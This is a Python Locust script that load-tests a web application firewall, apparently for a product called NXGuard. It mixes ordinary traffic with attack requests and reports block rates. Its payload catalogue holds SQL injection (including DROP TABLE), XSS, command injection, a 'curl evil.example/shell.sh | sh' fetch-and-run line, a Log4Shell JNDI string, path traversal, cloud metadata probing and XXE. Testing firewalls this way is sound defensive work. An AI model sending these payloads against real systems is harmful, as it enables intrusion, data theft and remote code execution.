import json
import os
import random
import re
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any
from urllib.parse import urlencode
from locust import FastHttpUser, between, events, task
from locust.runners import WorkerRunner

ATTACK_URL = os.getenv("NXG_ATTACK_URL", "http://localhost:8080/perf-test")
try:
    ATTACK_RATIO = max(0.0, min(1.0, float(os.getenv("NXG_ATTACK_RATIO", "0.30"))))
except ValueError:
    ATTACK_RATIO = 0.30

BLOCK_CODES = {
    int(code.strip())
    for code in os.getenv("NXG_BLOCK_CODES", "403").split(",")
    if code.strip().isdigit()
} or {403}

WAIT_MIN = float(os.getenv("NXG_WAIT_MIN", "0.05"))
WAIT_MAX = float(os.getenv("NXG_WAIT_MAX", "0.20"))
IP_POOL_SIZE = int(os.getenv("NXG_IP_POOL_SIZE", "200"))
GOTESTWAF_DIR = os.getenv("NXG_GOTESTWAF_DIR", "").strip()


@dataclass(frozen=True)
class AttackVector:
    category: str
    method: str = "GET"
    path_suffix: str = ""
    query: dict[str, str] = field(default_factory=dict)
    headers: dict[str, str] = field(default_factory=dict)
    body: str | None = None
    content_type: str | None = None


def _build_ip_pool(size: int) -> list[str]:
    if size <= 0:
        return []
    return [
        f"10.{(i // 64516) % 255}.{(i // 254) % 254}.{(i % 254) + 1}"
        for i in range(size)
    ]


def _unquote_yaml_scalar(raw: str) -> str:
    text = raw.strip()
    if len(text) >= 2 and text[0] == "'" and text[-1] == "'":
        return text[1:-1].replace("''", "'")
    if len(text) >= 2 and text[0] == '"' and text[-1] == '"':
        inner = text[1:-1]
        return bytes(inner, "utf-8").decode("unicode_escape")
    return text


def _load_gotestwaf_payloads(directory: str) -> list[AttackVector]:
    """Extracts GoTestWAF YAML payload list items using stdlib parsing."""
    if not directory:
        return []
    root = Path(directory)
    if not root.is_dir():
        return []

    vectors: list[AttackVector] = []
    for path in sorted(root.rglob("*.y*ml")):
        if not path.is_file():
            continue
        in_payload_block = False
        payload_indent = -1
        for raw_line in path.read_text(encoding="utf-8", errors="ignore").splitlines():
            stripped = raw_line.strip()
            if not stripped or stripped.startswith("#"):
                continue
            indent = len(raw_line) - len(raw_line.lstrip(" "))
            if re.match(r"^payload\s*:\s*$", stripped):
                in_payload_block = True
                payload_indent = indent
                continue
            if in_payload_block:
                if indent <= payload_indent and not stripped.startswith("- "):
                    in_payload_block = False
                    continue
                if stripped.startswith("- "):
                    val = _unquote_yaml_scalar(stripped[2:])
                    if val:
                        vectors.append(
                            AttackVector(
                                category="gotestwaf",
                                method="GET",
                                query={"q": val},
                            )
                        )
    return vectors


LEGIT_USER_AGENTS = [
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
]

LEGIT_TEMPLATES: list[dict[str, Any]] = [
    {"method": "GET", "query": {"page": "1", "limit": "20", "sort": "asc"}},
    {"method": "GET", "query": {"q": "status", "env": "prod"}},
    {"method": "GET", "query": {"region": "us-east-1", "format": "json"}},
    {
        "method": "POST",
        "json": {"event": "healthcheck", "service": "web-api", "latency_ms": 12},
    },
    {
        "method": "POST",
        "json": {"action": "metrics", "count": 5, "ok": True},
    },
]

BUILTIN_ATTACKS: list[AttackVector] = [
    # SQL Injection (OWASP CRS 942)
    AttackVector(category="sqli", method="GET", query={"id": "1' OR '1'='1' --"}),
    AttackVector(category="sqli", method="GET", query={"q": "1 UNION SELECT username,password FROM users--"}),
    AttackVector(
        category="sqli",
        method="POST",
        content_type="application/json",
        body=json.dumps({"username": "admin' OR 1=1#", "password": "x"}),
    ),
    AttackVector(category="sqli", method="GET", query={"filter": "1; DROP TABLE users;--"}),

    # Cross-Site Scripting (OWASP CRS 941)
    AttackVector(category="xss", method="GET", query={"q": "<script>alert(document.cookie)</script>"}),
    AttackVector(category="xss", method="GET", query={"name": "\"><img src=x onerror=alert(1)>"}),
    AttackVector(
        category="xss",
        method="POST",
        content_type="application/x-www-form-urlencoded",
        body="comment=%3Csvg%2Fonload%3Dalert(1)%3E",
    ),

    # Remote Code Execution / Command Injection (OWASP CRS 932)
    AttackVector(category="rce", method="GET", query={"cmd": "; cat /etc/passwd"}),
    AttackVector(category="rce", method="GET", query={"host": "127.0.0.1 && /bin/bash -i"}),
    AttackVector(
        category="rce",
        method="POST",
        content_type="application/json",
        body=json.dumps({"exec": "$(curl http://evil.example/shell.sh | sh)"}),
    ),

    # Local File Inclusion / Path Traversal (OWASP CRS 930)
    AttackVector(category="lfi", method="GET", query={"file": "../../../../etc/passwd"}),
    AttackVector(category="lfi", method="GET", path_suffix="/..%2f..%2fetc/passwd"),
    AttackVector(category="lfi", method="GET", query={"template": "/proc/self/environ"}),

    # Remote File Inclusion (OWASP CRS 931)
    AttackVector(category="rfi", method="GET", query={"include": "http://169.254.169.254/latest/meta-data/"}),
    AttackVector(category="rfi", method="GET", query={"page": "https://evil.example/payload.txt?"}),

    # Generic Injection / SSTI / XXE (OWASP CRS 934 / 921)
    AttackVector(category="injection", method="GET", query={"expr": "${jndi:ldap://evil.example/a}"}),
    AttackVector(category="injection", method="GET", query={"tpl": "{{7*7}}[[5*5]]"}),
    AttackVector(
        category="injection",
        method="POST",
        content_type="application/xml",
        body='<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><r>&e;</r>',
    ),

    # Scanner / Bad Bot Detection (OWASP CRS 913)
    AttackVector(category="scanner", method="GET", headers={"User-Agent": "sqlmap/1.7.8#stable (https://sqlmap.org)"}),
    AttackVector(category="scanner", method="GET", headers={"User-Agent": "Nikto/2.1.6"}),
    AttackVector(category="scanner", method="GET", path_suffix="/.env"),
]


IP_POOL = _build_ip_pool(IP_POOL_SIZE)
GOTESTWAF_VECTORS = _load_gotestwaf_payloads(GOTESTWAF_DIR)
ATTACK_CATALOG = BUILTIN_ATTACKS + GOTESTWAF_VECTORS


class AttackSimulationUser(FastHttpUser):
    """Simulates mixed legitimate traffic and OWASP/GoTestWAF attack load."""

    host = ATTACK_URL
    wait_time = between(WAIT_MIN, WAIT_MAX)

    def _base_headers(self, user_agent: str | None = None) -> dict[str, str]:
        headers = {"User-Agent": user_agent or random.choice(LEGIT_USER_AGENTS)}
        if IP_POOL:
            headers["X-Forwarded-For"] = random.choice(IP_POOL)
        return headers

    @task
    def send_mixed_traffic(self) -> None:
        if random.random() < ATTACK_RATIO:
            self._send_attack()
        else:
            self._send_legitimate()

    def _send_legitimate(self) -> None:
        tpl = random.choice(LEGIT_TEMPLATES)
        method = tpl["method"]
        headers = self._base_headers()
        url = ATTACK_URL
        body = None
        if "query" in tpl:
            sep = "&" if "?" in url else "?"
            url = f"{url}{sep}{urlencode(tpl['query'])}"
        if "json" in tpl:
            headers["Content-Type"] = "application/json"
            body = json.dumps(tpl["json"])

        with self.client.request(
            method,
            url,
            name=f"legit:{method}",
            headers=headers,
            data=body,
            catch_response=True,
        ) as resp:
            if resp.status_code in BLOCK_CODES:
                resp.failure(f"False positive (HTTP {resp.status_code})")
            elif resp.status_code == 429:
                resp.failure("Rate limited (HTTP 429)")
            elif resp.status_code >= 400:
                resp.failure(f"HTTP {resp.status_code}")
            else:
                resp.success()

    def _send_attack(self) -> None:
        vector = random.choice(ATTACK_CATALOG)
        headers = self._base_headers(vector.headers.get("User-Agent"))
        for k, v in vector.headers.items():
            headers[k] = v
        if vector.content_type:
            headers["Content-Type"] = vector.content_type

        base = ATTACK_URL.rstrip("/")
        url = f"{base}{vector.path_suffix}" if vector.path_suffix else ATTACK_URL
        if vector.query:
            sep = "&" if "?" in url else "?"
            url = f"{url}{sep}{urlencode(vector.query)}"

        with self.client.request(
            vector.method,
            url,
            name=f"attack:{vector.category}",
            headers=headers,
            data=vector.body,
            catch_response=True,
        ) as resp:
            if resp.status_code in BLOCK_CODES:
                resp.success()
            elif resp.status_code < 400:
                resp.failure(f"WAF bypass (HTTP {resp.status_code})")
            else:
                resp.failure(f"Unexpected HTTP {resp.status_code}")


@events.quitting.add_listener
def print_attack_summary(environment, **kwargs) -> None:
    """Prints legitimate pass rate, attack block rate, and per-category breakdown."""
    if isinstance(environment.runner, WorkerRunner):
        return

    entries = [
        entry
        for entry in environment.stats.entries.values()
        if entry.num_requests > 0 and (
            entry.name.startswith("legit:") or entry.name.startswith("attack:")
        )
    ]
    if not entries:
        return

    legit_entries = [e for e in entries if e.name.startswith("legit:")]
    attack_entries = sorted(
        (e for e in entries if e.name.startswith("attack:")),
        key=lambda e: e.name,
    )

    def _agg(group: list[Any]) -> tuple[int, int, float, float, float]:
        reqs = sum(e.num_requests for e in group)
        fails = sum(e.num_failures for e in group)
        rps = sum(e.total_rps for e in group)
        p50 = (
            sum(e.median_response_time * e.num_requests for e in group) / reqs
            if reqs
            else 0.0
        )
        p95 = max((e.get_response_time_percentile(0.95) for e in group), default=0.0)
        return reqs, fails, rps, p50, p95

    l_reqs, l_fails, l_rps, l_p50, l_p95 = _agg(legit_entries)
    a_reqs, a_fails, a_rps, a_p50, a_p95 = _agg(attack_entries)
    l_pass = ((l_reqs - l_fails) / l_reqs * 100.0) if l_reqs else 0.0
    a_block = ((a_reqs - a_fails) / a_reqs * 100.0) if a_reqs else 0.0

    print("\n================ NXGuard Attack Load Simulation ================")
    print(f"Target: {ATTACK_URL} | Attack Ratio: {ATTACK_RATIO:.0%} | Block Codes: {sorted(BLOCK_CODES)}")
    print("-" * 76)
    print(f"{'Traffic':<22} {'Reqs':>8} {'req/s':>9} {'Pass/Blk':>10} {'Fail/Byp':>10} {'p50(ms)':>8} {'p95(ms)':>8}")
    print("-" * 76)
    if l_reqs:
        print(
            f"{'Legitimate (Pass%)':<22} {l_reqs:>8} {l_rps:>9.2f} "
            f"{l_pass:>9.2f}% {l_fails:>10} {l_p50:>8.1f} {l_p95:>8.1f}"
        )
    if a_reqs:
        print(
            f"{'Attack (Blocked%)':<22} {a_reqs:>8} {a_rps:>9.2f} "
            f"{a_block:>9.2f}% {a_fails:>10} {a_p50:>8.1f} {a_p95:>8.1f}"
        )
    if attack_entries:
        print("-" * 76)
        for e in attack_entries:
            blk_pct = (1.0 - e.fail_ratio) * 100.0
            print(
                f"{e.name:<22} {e.num_requests:>8} {e.total_rps:>9.2f} "
                f"{blk_pct:>9.2f}% {e.num_failures:>10} "
                f"{e.median_response_time:>8.1f} {e.get_response_time_percentile(0.95):>8.1f}"
            )
    print("================================================================\n")
